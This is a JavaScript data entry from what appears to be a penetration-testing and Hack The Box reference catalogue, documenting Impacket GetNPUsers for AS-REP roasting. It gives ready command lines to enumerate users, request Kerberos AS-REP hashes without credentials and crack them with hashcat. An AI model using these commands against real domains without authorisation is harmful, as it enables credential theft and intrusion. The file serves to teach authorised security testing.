// ============================================================
// NullPath Tool — Impacket GetNPUsers (Tier 2)
// ============================================================
import { ToolCategory, ToolTier, Difficulty, HTBFrequency } from '../schema.js';

export default {
  id: 'impacket-getnpusers',
  name: 'Impacket GetNPUsers',
  category: ToolCategory.ACTIVE_DIRECTORY,
  tier: ToolTier.TIER_2,
  platforms: ['Linux'],
  website: 'https://github.com/fortra/impacket',
  github: 'https://github.com/fortra/impacket',

  whatItIs: {
    oneLiner: 'AS-REP Roasting — extract hashes from accounts with pre-auth disabled.',
    longDescription: 'GetNPUsers targets accounts that don\'t require Kerberos pre-authentication. It requests AS-REP tickets that can be cracked offline. Unlike Kerberoasting, AS-REP roasting can be performed without ANY domain credentials — only a username list is needed.',
    keyCapabilities: [
      'No credentials required — only username list',
      'Targets "Do not require Kerberos preauthentication" accounts',
      'Output in hashcat format (-m 18200)',
      'Can use wordlist of usernames for blind enumeration',
    ],
  },

  installation: {
    methods: [{ platform: 'Kali', command: 'sudo apt install python3-impacket', notes: 'Pre-installed' }],
    verifyCommand: 'impacket-GetNPUsers -h',
    requiredPrivileges: 'None (or domain user for enumeration)',
  },

  coreConcepts: [{ name: 'Flags', items: [
    { flag: 'domain/', name: 'Domain', description: 'Target domain (trailing slash)', difficulty: Difficulty.BEGINNER },
    { flag: '-usersfile', name: 'Users File', description: 'List of usernames to try', difficulty: Difficulty.BEGINNER },
    { flag: '-dc-ip', name: 'DC IP', description: 'Domain Controller IP', difficulty: Difficulty.BEGINNER },
    { flag: '-no-pass', name: 'No Password', description: 'Don\'t supply password (unauthenticated)', difficulty: Difficulty.BEGINNER },
    { flag: '-outputfile', name: 'Output', description: 'Save hashes to file', difficulty: Difficulty.BEGINNER },
    { flag: '-format hashcat', name: 'Format', description: 'Output format for cracking tool', difficulty: Difficulty.BEGINNER },
  ]}],

  beginnerUsage: [
    { title: 'Unauthenticated AS-REP Roast', command: 'impacket-GetNPUsers domain.local/ -dc-ip 10.10.10.x -usersfile users.txt -no-pass -outputfile asrep.txt', explanation: 'Try each username — if pre-auth disabled, get crackable hash. No creds needed.' },
    { title: 'Authenticated Enumeration', command: 'impacket-GetNPUsers domain.local/user:pass -dc-ip 10.10.10.x -outputfile asrep.txt', explanation: 'With creds, enumerate all vulnerable accounts automatically.' },
    { title: 'Crack AS-REP Hashes', command: 'hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt', explanation: 'Crack with hashcat mode 18200.' },
  ],

  htbRecipes: [{
    name: 'AS-REP Roast (No Creds)',
    frequency: HTBFrequency.OCCASIONAL, difficulty: Difficulty.BEGINNER,
    commands: [
      { step: 1, command: 'kerbrute userenum users.txt -d domain.htb --dc dc01', description: 'Find valid usernames' },
      { step: 2, command: 'impacket-GetNPUsers domain.htb/ -dc-ip dc01 -usersfile valid_users.txt -no-pass', description: 'AS-REP roast' },
      { step: 3, command: 'hashcat -m 18200 asrep.txt rockyou.txt', description: 'Crack' },
    ],
    seenIn: ['Forest', 'Sauna'],
  }],

  commonMistakes: [
    { mistake: 'Confusing with GetUserSPNs', why: 'GetNPUsers = AS-REP roast (pre-auth). GetUserSPNs = Kerberoast (SPN). Different attacks.', fix: 'AS-REP = -m 18200, Kerberoast = -m 13100.' },
  ],

  seeAlso: { tools: ['kerbrute', 'hashcat', 'bloodhound'], technologies: ['active-directory', 'kerberos'], externalLinks: [] },
};
